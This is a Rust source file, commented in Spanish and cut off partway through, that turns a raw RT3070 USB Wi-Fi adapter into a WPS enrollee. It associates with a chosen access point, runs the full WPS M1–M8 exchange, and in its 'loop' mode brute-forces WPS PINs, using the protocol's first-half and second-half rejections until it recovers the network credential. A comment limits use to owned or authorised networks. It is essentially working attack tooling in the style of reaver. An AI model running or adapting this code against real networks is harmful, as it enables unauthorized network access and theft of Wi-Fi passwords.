#![allow(dead_code)]
// E0-46 F2: sonda de transporte WPS enrollee sobre RT3070 crudo.
// Objetivo único de esta fase: probar la puerta de asociación 802.11
// (auth open + assoc con IE WPS) y que el AP responde con Identity Request
// tras EAPOL-Start. Sin PIN todavía (eso es F3, sobre wps_proto).
// Transporte TX/RX reutilizado de rt3070_assoc.rs (E0-25, layout medido).
// Uso: rt3070_wps assoc_probe <SSID> <BSSID> <canal> [MAC propia] [listen_ms]
// Solo redes propias/autorizadas. La salida clave es la linea RT3070_WPS_ASSOC_RESULT.
mod common;
mod wps_proto;

use common::*;
use std::time::{Duration, Instant};
use wps_proto::wps_attr;

const EP_TX: u8 = 0x01;
const EP_RX: u8 = 0x81;

fn parse_mac(s: &str) -> [u8; 6] {
    let p: Vec<u8> = s.split([':', '-']).filter_map(|x| u8::from_str_radix(x, 16).ok()).collect();
    if p.len() != 6 {
        eprintln!("MAC invalida: {s}");
        std::process::exit(2);
    }
    [p[0], p[1], p[2], p[3], p[4], p[5]]
}

fn mac_hex(m: &[u8; 6]) -> String {
    m.iter().map(|b| format!("{b:02x}")).collect()
}

fn mgmt(fc: u16, da: &[u8; 6], sa: &[u8; 6], bssid: &[u8; 6], body: &[u8]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + body.len());
    f.extend_from_slice(&fc.to_le_bytes());
    f.extend_from_slice(&[0, 0]);
    f.extend_from_slice(da);
    f.extend_from_slice(sa);
    f.extend_from_slice(bssid);
    f.extend_from_slice(&[0, 0]);
    f.extend_from_slice(body);
    f
}

/// Envio con el layout TX medido (TXWI + TXINFO, igual que rt3070_assoc).
fn send(h: &rusb::DeviceHandle<rusb::Context>, frame: &[u8], ack: bool) -> bool {
    let txwi = txwi_bytes(frame.len() as u16, ack, 1);
    let mut payload = Vec::new();
    payload.extend_from_slice(&txwi);
    payload.extend_from_slice(frame);
    while payload.len() % 4 != 0 {
        payload.push(0);
    }
    let total = payload.len() as u16;
    let info_w0: u32 = (total as u32) | (1 << 24) | (2 << 25);
    let mut out = Vec::new();
    out.extend_from_slice(&info_w0.to_le_bytes());
    out.extend_from_slice(&payload);
    out.extend_from_slice(&[0u8; 4]);
    // Receta de armado compartida (default = rt2800usb exacto, sin pulso y sin
    // las escrituras 0x308c/0x308e que atascaban el DMA en 2 URBs; ver
    // common::arm_tx_dma). Antes cada send() rearmaba con pulso+SANO.
    arm_tx_dma(h);
    mcu_cmds_november(h);
    let ok = match h.write_bulk(EP_TX, &out, Duration::from_millis(1000)) {
        Ok(_) => true,
        Err(rusb::Error::Timeout) => {
            // Mismo arreglo que en listen(): limpiar el halt y reintentar una vez.
            let _ = h.clear_halt(EP_TX);
            match h.write_bulk(EP_TX, &out, Duration::from_millis(1000)) {
                Ok(_) => true,
                Err(e) => {
                    println!("  bulk EP0x01 ERR tras reintento: {e:?}");
                    false
                }
            }
        }
        Err(e) => {
            println!("  bulk EP0x01 ERR: {e:?}");
            false
        }
    };
    if ok {
        // El feedback TX_STA_FIFO puede tardar; drenar tras una pausa corta
        // (inmediato siempre salía vacío en las corridas F2).
        std::thread::sleep(Duration::from_millis(60));
    }
    for l in drain_tx_status(h, 8) {
        println!("  [status] {l}");
    }
    ok
}

/// Escucha EP 0x81 `ms` ms; devuelve frames 802.11 sin FCS.
fn listen(h: &rusb::DeviceHandle<rusb::Context>, ms: u64) -> Vec<Vec<u8>> {
    let _ = h.clear_halt(EP_RX);
    let deadline = Instant::now() + Duration::from_millis(ms);
    let mut buf = vec![0u8; 8192];
    let mut out: Vec<Vec<u8>> = Vec::new();
    while Instant::now() < deadline {
        match h.read_bulk(EP_RX, &mut buf, Duration::from_millis(200)) {
            Ok(n) if n >= 4 => {
                for f in walk_rx(&buf[..n]) {
                    let keep = f.data.len().saturating_sub(4);
                    if keep >= 24 {
                        out.push(f.data[..keep].to_vec());
                    }
                }
            }
            Ok(_) => {}
            Err(rusb::Error::Timeout) => {}
            Err(rusb::Error::Pipe) => {
                let _ = h.clear_halt(EP_RX);
                std::thread::sleep(Duration::from_millis(20));
            }
            Err(_) => std::thread::sleep(Duration::from_millis(20)),
        }
    }
    out
}

fn fc_of(w: &[u8]) -> (u8, u8, bool, bool) {
    let fc = u16::from_le_bytes([w[0], w[1]]);
    (
        ((fc >> 2) & 3) as u8,
        ((fc >> 4) & 15) as u8,
        (fc >> 8) & 1 == 1,
        (fc >> 9) & 1 == 1,
    )
}

fn rsn_ie_generic() -> Vec<u8> {
    // WPA2-PSK AES como rt3070_assoc, con MFPC (bit6) anunciado.
    let mut r = Vec::new();
    r.extend_from_slice(&1u16.to_le_bytes());
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x04]);
    r.extend_from_slice(&1u16.to_le_bytes());
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x04]);
    r.extend_from_slice(&1u16.to_le_bytes());
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x02]);
    r.extend_from_slice(&0x0040u16.to_le_bytes()); // RSN caps: MFPC=1
    r.extend_from_slice(&0u16.to_le_bytes()); // PMKID count 0
    let mut ie = vec![48, r.len() as u8];
    ie.extend_from_slice(&r);
    ie
}

fn rsn_ie_from_beacon(frames: &[Vec<u8>], bssid: &[u8; 6]) -> Option<Vec<u8>> {
    for w in frames {
        let (ft, sub, _, _) = fc_of(w);
        if ft != 0 || sub != 8 || w.len() < 38 {
            continue;
        }
        // addr2 (SA) en beacon = BSSID
        if w[10..16] != *bssid {
            continue;
        }
        let mut i = 36usize;
        while i + 2 <= w.len() {
            let id = w[i];
            let l = w[i + 1] as usize;
            if i + 2 + l > w.len() {
                break;
            }
            if id == 48 {
                return Some(w[i..i + 2 + l].to_vec());
            }
            i += 2 + l;
        }
    }
    None
}

fn wps_assoc_ie() -> Vec<u8> {
    // IE vendor 221: OUI 00:50:F2 + tipo 0x01 (WPS) + atributos enrollee.
    let mut body = vec![0x00, 0x50, 0xF2, 0x01];
    body.extend_from_slice(&wps_attr(0x104A, &[0x10])); // Version
    body.extend_from_slice(&wps_attr(0x1044, &[1])); // WPSState not configured
    body.extend_from_slice(&wps_attr(0x1008, &0x0104u16.to_be_bytes())); // ConfigMethods LABEL|KEYPAD
    body.extend_from_slice(&wps_attr(0x1012, &0x0002u16.to_be_bytes())); // DevPasswordID PIN
    let mut ie = vec![221, body.len() as u8];
    ie.extend_from_slice(&body);
    ie
}

fn rates_ie() -> Vec<u8> {
    vec![1, 4, 0x82, 0x84, 0x8b, 0x96, 50, 8, 0x0c, 0x12, 0x18, 0x24, 0x30, 0x48, 0x60, 0x6c]
}

/// Trama data ToDS con EAPOL-Start (802.1X tipo 1, len 0).
fn eapol_start(bssid: &[u8; 6], sta: &[u8; 6]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + 8 + 4);
    f.extend_from_slice(&0x0108u16.to_le_bytes()); // data, ToDS=1
    f.extend_from_slice(&[0, 0]);
    f.extend_from_slice(bssid);
    f.extend_from_slice(sta);
    f.extend_from_slice(bssid);
    f.extend_from_slice(&[0, 0]);
    f.extend_from_slice(&[0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e]);
    f.extend_from_slice(&[0x02, 0x01, 0x00, 0x00]);
    f
}

/// Si el frame es EAPOL del AP, devuelve (code_eap, type_eap).
fn eapol_of(w: &[u8], bssid: &[u8; 6], sta: &[u8; 6]) -> Option<(u8, u8)> {
    let (ft, sub, to_ds, from_ds) = fc_of(w);
    if ft != 2 {
        return None;
    }
    let mut hlen = 24usize;
    if to_ds && from_ds {
        hlen += 6;
    }
    if sub >= 8 {
        hlen += 2;
    }
    if w.len() < hlen + 12 {
        return None;
    }
    // addr1/addr2 segun direccion: en FromDS, addr1=STA(addr1 4..10), addr2=BSSID(10..16)
    if w[4..10] != *sta || w[10..16] != *bssid {
        return None;
    }
    if w[hlen..hlen + 8] != [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e] {
        return None;
    }
    // 802.1X: ver, tipo, len. EAP: code, id, len, type.
    let eoff = hlen + 12;
    if w.len() < eoff + 5 {
        return None;
    }
    Some((w[eoff], w[eoff + 4]))
}

fn dump_state(h: &rusb::DeviceHandle<rusb::Context>, tag: &str) {
    println!("== {tag} MAC_CSR0={:#010x} SYS_CTRL={:#010x} DMA={:#010x} STATUS={:#010x} RXFILT={:#010x} CNT0={} CNT1={} CNT2={} ==",
        reg_read(h, MAC_CSR0).unwrap_or(0xffff_ffff),
        reg_read(h, MAC_SYS_CTRL).unwrap_or(0xffff_ffff),
        reg_read(h, USB_DMA_CFG).unwrap_or(0xffff_ffff),
        reg_read(h, MAC_STATUS_CFG).unwrap_or(0xffff_ffff),
        reg_read(h, RX_FILTER_CFG).unwrap_or(0xffff_ffff),
        reg_read(h, RX_STA_CNT0).unwrap_or(0xffff_ffff),
        reg_read(h, RX_STA_CNT1).unwrap_or(0xffff_ffff),
        reg_read(h, RX_STA_CNT2).unwrap_or(0xffff_ffff));
    print!("BBP[{tag}]:");
    for r in 0u8..128 {
        let v = bbp_read_direct(h, r).unwrap_or(0xff);
        print!(" {r}:{v:02x}");
        if r % 16 == 15 { println!(); print!("  "); }
    }
    println!();
    print!("RF[{tag}]:");
    for r in 0u8..64 {
        let v = rfcsr_read(h, r).unwrap_or(0xff);
        print!(" {r}:{v:02x}");
        if r % 16 == 15 { println!(); print!("  "); }
    }
    println!();
}

fn dump_mode() {
    let h = match open_rt3070() {
        Ok(h) => h,
        Err(e) => {
            eprintln!("open: {e:?}");
            std::process::exit(1);
        }
    };
    bbp_set_via_mcu(false);
    println!("== EFUSE present={} ==", efuse_present(&h));
    for l in efuse_dump(&h, 64) {
        println!("{l}");
    }
    dump_state(&h, "PRE");
    match init_radio(&h, 1, "rt2870.bin") {
        Ok(log) => {
            for l in &log {
                println!("init: {l}");
            }
        }
        Err(e) => {
            println!("RT3070_WPS_DUMP_RESULT error=init {e}");
            return;
        }
    }
    dump_state(&h, "POSTINIT");
    // Escucha corta tras init: ¿CCA se mueve?
    let c1 = reg_read(&h, RX_STA_CNT1).unwrap_or(0);
    std::thread::sleep(Duration::from_millis(2500));
    let c1b = reg_read(&h, RX_STA_CNT1).unwrap_or(0);
    println!("RT3070_WPS_DUMP_RESULT cca_delta_2s={}", c1b.wrapping_sub(c1));
    // Experimento RFCSR1: forzar 0xF1 (vendor vivo) en vez de RMW con bit0 leido.
    let before = rfcsr_read(&h, 1).unwrap_or(0xff);
    let _ = rfcsr_write(&h, 1, 0xf1);
    std::thread::sleep(Duration::from_millis(50));
    let after = rfcsr_read(&h, 1).unwrap_or(0xff);
    println!("RFCSR1 force: before=0x{before:02x} write=0xf1 readback=0x{after:02x}");
    let c2 = reg_read(&h, RX_STA_CNT1).unwrap_or(0);
    std::thread::sleep(Duration::from_millis(2500));
    let c2b = reg_read(&h, RX_STA_CNT1).unwrap_or(0);
    println!("RT3070_WPS_DUMP_RESULT2 cca_delta_2s_tras_forzar_f1={}", c2b.wrapping_sub(c2));
    // Y si CCA se mueve, contar beacons 2 s en CH1.
    let frames = listen(&h, 2000);
    let beacons = frames.iter().filter(|w| { let (t, s, _, _) = fc_of(w); t == 0 && s == 8 }).count();
    println!("RT3070_WPS_DUMP_RESULT3 frames={} beacons_ch1={}", frames.len(), beacons);
}


fn eap_frame(bssid: &[u8; 6], sta: &[u8; 6], eap: &[u8]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + 8 + 4 + eap.len());
    f.extend_from_slice(&0x0108u16.to_le_bytes()); // data, ToDS=1
    f.extend_from_slice(&0u16.to_le_bytes());
    f.extend_from_slice(bssid);
    f.extend_from_slice(sta);
    f.extend_from_slice(bssid);
    f.extend_from_slice(&0u16.to_le_bytes());
    f.extend_from_slice(&[0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e]);
    f.extend_from_slice(&[0x02, 0x00]); // 802.1X ver2, packet
    f.extend_from_slice(&(eap.len() as u16).to_be_bytes());
    f.extend_from_slice(eap);
    f
}

fn parse_eap(w: &[u8], bssid: &[u8; 6], sta: &[u8; 6]) -> Option<(u8, u8, u8, usize)> {
    let (ft, sub, to_ds, from_ds) = fc_of(w);
    if ft != 2 { return None; }
    let mut hlen = 24usize;
    if to_ds && from_ds { hlen += 6; }
    if sub >= 8 { hlen += 2; }
    if w.len() < hlen + 12 { return None; }
    // FromDS: addr1=STA addr2=BSSID
    if w[4..10] != *sta || w[10..16] != *bssid { return None; }
    if w[hlen..hlen + 8] != [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e] { return None; }
    let dlen = u16::from_be_bytes([w[hlen + 10], w[hlen + 11]]) as usize;
    let eoff = hlen + 12;
    if dlen < 5 || eoff + 4 > w.len() { return None; }
    Some((w[eoff], w[eoff + 1], w[eoff + 4], eoff + 5))
}

fn wps_cancel_requested() -> bool {
    std::env::var("RT3070_WPS_CANCEL_FILE").ok().filter(|s| !s.is_empty())
        .map(|p| std::path::Path::new(&p).exists()).unwrap_or(false)
}
fn wps_mask(_pin: &[u8]) -> &'static str { "********" }

struct Rt3070WpsReport {
    associated: bool,
    identity: bool,
    m1: bool, m2: bool, m3: bool, m4: bool, m5: bool, m6: bool, m7: bool, m8: bool,
    eap_fail: bool, eap_success: bool,
    cfg_error: Option<u16>,
    cred: Option<wps_proto::Credential>,
    cancelled: bool,
    inconclusive: Option<String>,
    pin: Option<[u8; 8]>,
}

impl Rt3070WpsReport {
    fn outcome(&self) -> wps_proto::PinAttemptOutcome {
        if let Some(c) = &self.cred { return wps_proto::PinAttemptOutcome::Credential(c.clone()); }
        if self.cancelled { return wps_proto::PinAttemptOutcome::Cancelled; }
        if self.m4 && self.cfg_error == Some(wps_proto::CFG_DEV_PWD_AUTH_FAILURE) && !self.m5 {
            return wps_proto::PinAttemptOutcome::FirstHalfRejected(wps_proto::CFG_DEV_PWD_AUTH_FAILURE);
        }
        if self.m6 && self.cfg_error == Some(wps_proto::CFG_DEV_PWD_AUTH_FAILURE) {
            return wps_proto::PinAttemptOutcome::SecondHalfRejected(wps_proto::CFG_DEV_PWD_AUTH_FAILURE);
        }
        if self.m4 && self.m6 {
            if let Some(pin) = self.pin {
                return wps_proto::PinAttemptOutcome::PinConfirmed(pin);
            }
        }
        if let Some(c) = self.cfg_error {
            if c == 15 || c == 18 { return wps_proto::PinAttemptOutcome::Locked(c); }
            if c == 0 {
                // M4 aceptado (cfg_error=0); si falta M6/M8, inconcluso, no bloqueado.
                return wps_proto::PinAttemptOutcome::Inconclusive(
                    self.inconclusive.clone().unwrap_or_else(|| "M4 ok sin M6/M8 completo".to_string()),
                );
            }
            return wps_proto::PinAttemptOutcome::Locked(c);
        }
        wps_proto::PinAttemptOutcome::Inconclusive(self.inconclusive.clone().unwrap_or_else(|| "sin respuesta M8/credencial".into()))
    }
}

fn send_eapol_start(h: &rusb::DeviceHandle<rusb::Context>, bssid: &[u8;6], sta: &[u8;6]) {
    let f = eapol_start(bssid, sta);
    let _ = send(h, &f, false);
}


fn wps_attempt_rt3070(
    h: &rusb::DeviceHandle<rusb::Context>,
    bssid: &[u8; 6], sta: &[u8; 6], _ssid: &[u8], _rsn_ie: &[u8],
    pin: &[u8; 8], timeout: Duration,
) -> Rt3070WpsReport {
    use rand::RngCore;
    let mut rng = rand::thread_rng();
    let mut rep = Rt3070WpsReport { associated:true, identity:false, m1:false,m2:false,m3:false,m4:false,m5:false,m6:false,m7:false,m8:false, eap_fail:false, eap_success:false, cfg_error:None, cred:None, cancelled:false, inconclusive:None, pin:Some(*pin) };
    if wps_cancel_requested() { rep.cancelled = true; return rep; }

    // EAPOL-Start (reaver-style, sin PSK; asume ya asociado a nivel 802.11)
    for _ in 0..2 {
        send_eapol_start(h, bssid, sta);
        std::thread::sleep(Duration::from_millis(120));
    }

    let mut identity_eid: u8 = 0;
    let mut m1_bytes: Vec<u8> = Vec::new();
    let mut m2_payload: Vec<u8>;
    let mut m3_bytes: Vec<u8> = Vec::new();
    let mut m4_payload: Vec<u8>;
    let mut m5_bytes: Vec<u8> = Vec::new();
    let mut m6_payload: Vec<u8>;
    let mut m7_bytes: Vec<u8> = Vec::new();
    let mut m1_sent = false;
    let mut last_m1 = Instant::now() - Duration::from_secs(10);
    let mut last_estart = Instant::now();

    // Sesión enrollee nueva por PIN (nonce/UUID nuevos; privk DH por intento).
    let mut nonce_e = [0u8; 16];
    rng.fill_bytes(&mut nonce_e);
    let mut uuid_e = [0u8; 16];
    {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(sta);
        hasher.update(nonce_e);
        uuid_e.copy_from_slice(&hasher.finalize()[..16]);
    }
    let prime = wps_proto::dh_prime();
    let privk = loop {
        let mut rb = [0u8; 192];
        rng.fill_bytes(&mut rb);
        let v = num_bigint::BigUint::from_bytes_be(&rb);
        if v >= num_bigint::BigUint::from(2u32) && v < prime { break v; }
    };
    let mut session = wps_proto::EnrolleeSession::new(*sta, uuid_e, nonce_e, privk);

    let deadline = Instant::now() + timeout;
    while Instant::now() < deadline {
        if wps_cancel_requested() { rep.cancelled = true; break; }
        if rep.m8 && rep.cred.is_some() { break; }

        if rep.identity && !m1_sent {
            m1_bytes = session.build_m1();
            let eap = wps_proto::build_eap_wfa(2, identity_eid, 0x04, &m1_bytes);
            let frame = eap_frame(bssid, sta, &eap);
            let _ = send(h, &frame, false);
            m1_sent = true; rep.m1 = true; last_m1 = Instant::now();
            println!("RT3070_WPS M1 sent len={}", m1_bytes.len());
        }
        if rep.m1 && !rep.m2 && last_m1.elapsed() > Duration::from_secs(2) && !m1_bytes.is_empty() {
            last_m1 = Instant::now();
            let eap = wps_proto::build_eap_wfa(2, identity_eid, 0x04, &m1_bytes);
            let _ = send(h, &eap_frame(bssid, sta, &eap), false);
            println!("RT3070_WPS m1_resend");
        }
        if !rep.identity && last_estart.elapsed() > Duration::from_secs(2) {
            last_estart = Instant::now();
            send_eapol_start(h, bssid, sta);
        }

        for w in listen(h, 250) {
            let Some((code, eid, etype, boff)) = parse_eap(&w, bssid, sta) else { continue };
            println!("RT3070_WPS_FRAME code={code} id={eid} type=0x{etype:02x} len={}", w.len());
            if code == 4 {
                rep.eap_fail = true;
                rep.inconclusive = Some("EAP failure".into());
                return rep;
            }
            if code == 3 { rep.eap_success = true; continue; }
            if code == 1 && etype == 1 {
                rep.identity = true; identity_eid = eid;
                let mut eap = vec![2u8, eid, 0, 0, 1];
                eap.extend_from_slice(sta);
                let l=(eap.len() as u16).to_be_bytes(); eap[2]=l[0]; eap[3]=l[1];
                let _ = send(h, &eap_frame(bssid, sta, &eap), false);
                println!("RT3070_WPS identity_resp");
                continue;
            }
            if code != 1 || etype != 0xFE || w.len() < boff + 8 || boff < 5 { continue; }
            if w[boff..boff+3] != [0x00,0x37,0x2A] { continue; }
            let opcode = w[boff+7];
            let eap_len = u16::from_be_bytes([w[boff-3], w[boff-2]]) as usize;
            let body_end = (boff-5 + eap_len).min(w.len());
            let payload = &w[(boff+8).min(w.len())..body_end];
            match opcode {
                0x04 => { // M2
                    rep.m2 = true;
                    m2_payload = payload.to_vec();
                    match session.process_m2(&m2_payload, &m1_bytes, pin) {
                        Ok(()) => {
                            let mut es1 = [0u8;16]; let mut es2=[0u8;16];
                            rng.fill_bytes(&mut es1); rng.fill_bytes(&mut es2);
                            match session.build_m3(&m2_payload, es1, es2) {
                                Ok(m3) => {
                                    m3_bytes = m3.clone();
                                    let eap = wps_proto::build_eap_wfa(2, eid, 0x04, &m3);
                                    let _ = send(h, &eap_frame(bssid, sta, &eap), false);
                                    rep.m3 = true;
                                    println!("RT3070_WPS M3 sent len={}", m3.len());
                                }
                                Err(e) => { rep.inconclusive = Some(format!("m3: {e}")); return rep; }
                            }
                        }
                        Err(e) => { rep.inconclusive = Some(format!("m2: {e}")); return rep; }
                    }
                }
                0x07 => { // M4
                    rep.m4 = true;
                    m4_payload = payload.to_vec();
                    match session.process_m4(&m4_payload, &m3_bytes) {
                        Ok(()) => {
                            rep.cfg_error = Some(0);
                            let mut iv5=[0u8;16]; rng.fill_bytes(&mut iv5);
                            match session.build_m5(&m4_payload, &iv5) {
                                Ok(m5) => {
                                    m5_bytes = m5.clone();
                                    let eap = wps_proto::build_eap_wfa(2, eid, 0x04, &m5);
                                    let _ = send(h, &eap_frame(bssid, sta, &eap), false);
                                    rep.m5 = true;
                                    println!("RT3070_WPS M5 sent");
                                }
                                Err(e) => { rep.inconclusive = Some(format!("m5: {e}")); return rep; }
                            }
                        }
                        Err(wps_proto::WpsError::FirstHalfMismatch) => {
                            rep.cfg_error = Some(wps_proto::CFG_DEV_PWD_AUTH_FAILURE);
                            println!("RT3070_WPS M4 rechazo primera mitad");
                            return rep;
                        }
                        Err(wps_proto::WpsError::Config(c)) => { rep.cfg_error = Some(c); return rep; }
                        Err(e) => { rep.inconclusive = Some(format!("m4: {e}")); return rep; }
                    }
                }
                0x09 => { // M6
                    rep.m6 = true;
                    m6_payload = payload.to_vec();
                    match session.process_m6(&m6_payload, &m5_bytes) {
                        Ok(()) => {
                            let mut iv7=[0u8;16]; rng.fill_bytes(&mut iv7);
                            match session.build_m7(&m6_payload, &iv7) {
                                Ok(m7) => {
                                    m7_bytes = m7.clone();
                                    let eap = wps_proto::build_eap_wfa(2, eid, 0x04, &m7);
                                    let _ = send(h, &eap_frame(bssid, sta, &eap), false);
                                    rep.m7 = true;
                                    println!("RT3070_WPS M7 sent");
                                }
                                Err(e) => { rep.inconclusive = Some(format!("m7: {e}")); return rep; }
                            }
                        }
                        Err(wps_proto::WpsError::SecondHalfMismatch) => {
                            rep.cfg_error = Some(wps_proto::CFG_DEV_PWD_AUTH_FAILURE);
                            println!("RT3070_WPS M6 rechazo segunda mitad");
                            return rep;
                        }
                        Err(wps_proto::WpsError::Config(c)) => { rep.cfg_error = Some(c); return rep; }
                        Err(e) => { rep.inconclusive = Some(format!("m6: {e}")); return rep; }
                    }
                }
                0x0b => { // M8
                    rep.m8 = true;
                    match session.process_m8(payload, &m7_bytes) {
                        Ok(cred) => { rep.cred = Some(cred); println!("RT3070_WPS M8 credencial OK"); return rep; }
                        Err(e) => { rep.inconclusive = Some(format!("m8: {e}")); return rep; }
                    }
                }
                _ => {}
            }
        }
    }
    if rep.inconclusive.is_none() && rep.cred.is_none() { rep.inconclusive = Some("timeout".into()); }
    rep
}
fn main() {
    let a: Vec<String> = std::env::args().collect();
    let mode = a.get(1).map(|s| s.as_str()).unwrap_or("");
    if mode == "dump" {
        dump_mode();
        return;
    }
    if mode == "pin" || mode == "loop" {
        // Uso: rt3070_wps pin <SSID> <BSSID> <canal> <pin8|auto:P1:P2> [max_attempts] [delay_ms] [step_timeout_ms] [MAC]
        let ssid = a.get(2).cloned().unwrap_or_default();
        let bssid = parse_mac(a.get(3).map(|s| s.as_str()).unwrap_or("00:00:00:00:00:00"));
        let chan: u8 = a.get(4).and_then(|s| s.parse().ok()).unwrap_or(1);
        let pin_arg = a.get(5).cloned().unwrap_or_else(|| "auto".into());
        let max_attempts: u64 = a.get(6).and_then(|s| s.parse().ok()).unwrap_or(100);
        let delay_ms: u64 = a.get(7).and_then(|s| s.parse().ok()).unwrap_or(200);
        let step_timeout_ms: u64 = a.get(8).and_then(|s| s.parse().ok()).unwrap_or(15000);
        let sta = parse_mac(a.get(9).map(|s| s.as_str()).unwrap_or("DE:AD:BE:EF:13:37"));
        if ssid.is_empty() || ssid.len() > 32 { eprintln!("SSID invalido"); std::process::exit(2); }
        let single_pin: Option<[u8;8]> = if pin_arg.len() == 8 && pin_arg.bytes().all(|b| b.is_ascii_digit()) {
            let mut p=[0u8;8]; for (i,b) in pin_arg.bytes().enumerate(){ p[i]=b-b'0'; } Some(p)
        } else { None };
        let loop_start: Option<(u16,u16)> = if single_pin.is_some() { None }
            else if pin_arg == "auto" { Some((0,0)) }
            else if let Some(rest)=pin_arg.strip_prefix("auto:") { let mut it=rest.split(':'); Some((it.next().and_then(|x| x.parse().ok()).unwrap_or(0), it.next().and_then(|x| x.parse().ok()).unwrap_or(0))) }
            else { None };
        if single_pin.is_none() && loop_start.is_none() { println!("RT3070_WPS_PROBE_RESULT error=arg_inv"); return; }

        let h = match open_rt3070() { Ok(h)=>h, Err(e)=>{ println!("RT3070_WPS_PROBE_RESULT error=open {:?}", e); return; } };
        match init_radio(&h, chan, "rt2870.bin") {
            Ok(log)=> for l in &log { println!("init: {l}"); },
            Err(e)=> { println!("RT3070_WPS_PROBE_RESULT error=init {e}"); return; }
        }
        let dw0 = u32::from_le_bytes(sta[0..4].try_into().unwrap());
        let dw1 = (sta[4] as u32) | ((sta[5] as u32) << 8);
        let _ = reg_write(&h, MAC_ADDR_DW0, dw0); let _ = reg_write(&h, MAC_ADDR_DW1, dw1);
        let bw0 = u32::from_le_bytes(bssid[0..4].try_into().unwrap());
        let bw1 = (bssid[4] as u32) | ((bssid[5] as u32) << 8);
        let _ = reg_write(&h, MAC_BSSID_DW0, bw0); let _ = reg_write(&h, MAC_BSSID_DW1, bw1);
        let _ = rx_filter_monitor(&h); let _ = h.clear_halt(EP_RX); std::thread::sleep(Duration::from_millis(30));
        println!("RT3070_WPS start ssid={:?} bssid={} sta={} chan={} mode={}", ssid, mac_hex(&bssid), mac_hex(&sta), chan, mode);

        // beacon/RSN
        let pre = listen(&h, 900);
        let beacons = pre.iter().filter(|w| { let (t,s,_,_)=fc_of(w); t==0 && s==8 }).count();
        let rsn_ie = rsn_ie_from_beacon(&pre, &bssid).unwrap_or_else(rsn_ie_generic);
        println!("pre-beacons={beacons} rsn_ie={}B", rsn_ie.len());

        // Auth
        let auth_frame = mgmt(0x00b0, &bssid, &sta, &bssid, &[0,0,1,0,0,0]);
        let mut auth_status: Option<u16> = None;
        for _ in 0..3 {
            if auth_status == Some(0) { break; }
            let _ = send(&h, &auth_frame, false);
            for w in listen(&h, 700) {
                let (ft,sub,_,_) = fc_of(&w);
                if ft==0 && sub==11 && w[10..16]==bssid && w.len()>=30 { // Auth Resp body: AuthAlg(2)@24 + Seq(2)@26 + Status(2)@28.
                auth_status = Some(u16::from_le_bytes([w[28], w[29]])); }
            }
        }
        // Assoc
        let mut body = vec![0x01,0x04,0x0a,0x00];
        body.push(0); body.push(ssid.len() as u8); body.extend_from_slice(ssid.as_bytes());
        body.extend_from_slice(&rates_ie()); body.extend_from_slice(&rsn_ie); body.extend_from_slice(&wps_assoc_ie());
        let assoc_frame = mgmt(0x0000, &bssid, &sta, &bssid, &body);
        let mut assoc_status: Option<u16> = None;
        for _ in 0..3 {
            if assoc_status == Some(0) { break; }
            let _ = send(&h, &assoc_frame, false);
            for w in listen(&h, 1500) {
                let (ft,sub,_,_) = fc_of(&w);
                if ft==0 && (sub==1||sub==3) && w[10..16]==bssid && w.len()>=28 { // Assoc/Reassoc Resp body: Capability(2)@24 + Status(2)@26 + AID(2)@28.
                assoc_status = Some(u16::from_le_bytes([w[26], w[27]])); println!("Assoc Response sub={sub} status={:?}", assoc_status); }
            }
        }
        let associated = assoc_status == Some(0);
        println!("RT3070_WPS assoc_status={:?}", assoc_status);
        if !associated {
            println!("RT3070_WPS_PROBE_RESULT assoc={:?} identity=false m1=false m2=false m3=false m4=false m5=false m6=false m7=false m8=false cred=false eap_success=false attempts=0 loop=unassociated pin=********", assoc_status);
            return;
        }

        let timeout = Duration::from_millis(step_timeout_ms);
        let mut final_rep: Option<Rt3070WpsReport> = None;
        let mut loop_stop: Option<wps_proto::PinLoopStop> = None;
        if let Some(pin) = single_pin {
            let rep = wps_attempt_rt3070(&h, &bssid, &sta, ssid.as_bytes(), &rsn_ie, &pin, timeout);
            final_rep = Some(rep);
        } else if let Some((p1,p2)) = loop_start {
            let mut sched = wps_proto::PinScheduler::starting_at(p1,p2);
            let mut attempted = 0u64;
            let stop = wps_proto::PinScheduler::run_pin_loop(&mut sched, max_attempts, |pin| {
                if attempted > 0 && delay_ms > 0 { std::thread::sleep(Duration::from_millis(delay_ms)); }
                attempted += 1;
                let rep = wps_attempt_rt3070(&h, &bssid, &sta, ssid.as_bytes(), &rsn_ie, pin, timeout);
                let outcome = rep.outcome();
                let label = match &outcome {
                    wps_proto::PinAttemptOutcome::FirstHalfRejected(_) => "primera_mitad_rechazada",
                    wps_proto::PinAttemptOutcome::SecondHalfRejected(_) => "segunda_mitad_rechazada",
                    wps_proto::PinAttemptOutcome::Credential(_) => "credencial",
                    wps_proto::PinAttemptOutcome::PinConfirmed(_) => "pin_confirmed",
                    wps_proto::PinAttemptOutcome::Locked(_) => "bloqueado",
                    wps_proto::PinAttemptOutcome::Cancelled => "cancelado",
                    wps_proto::PinAttemptOutcome::Inconclusive(_) => "inconcluso",
                };
                println!("RT3070_WPS_LOOP intento={} pin={} m4={} m6={} resultado={}", attempted, wps_mask(pin), rep.m4, rep.m6, label);
                final_rep = Some(rep);
                outcome
            });
            loop_stop = Some(stop);
        }
        let rep = final_rep.unwrap_or(Rt3070WpsReport { associated:true, identity:false, m1:false,m2:false,m3:false,m4:false,m5:false,m6:false,m7:false,m8:false, eap_fail:false, eap_success:false, cfg_error:None, cred:None, cancelled:false, inconclusive:Some("sin intento".into()), pin:None });
        let cred = rep.cred.clone();
        let (loop_kind, attempts) = match &loop_stop {
            Some(wps_proto::PinLoopStop::Credential { attempts, .. }) => ("credential".to_string(), *attempts),
            Some(wps_proto::PinLoopStop::Exhausted { attempts }) => ("exhausted".to_string(), *attempts),
            Some(wps_proto::PinLoopStop::MaxAttempts { attempts }) => ("max_attempts".to_string(), *attempts),
            Some(wps_proto::PinLoopStop::Locked { attempts, .. }) => ("locked".to_string(), *attempts),
            Some(wps_proto::PinLoopStop::PinConfirmed { attempts, pin }) => {
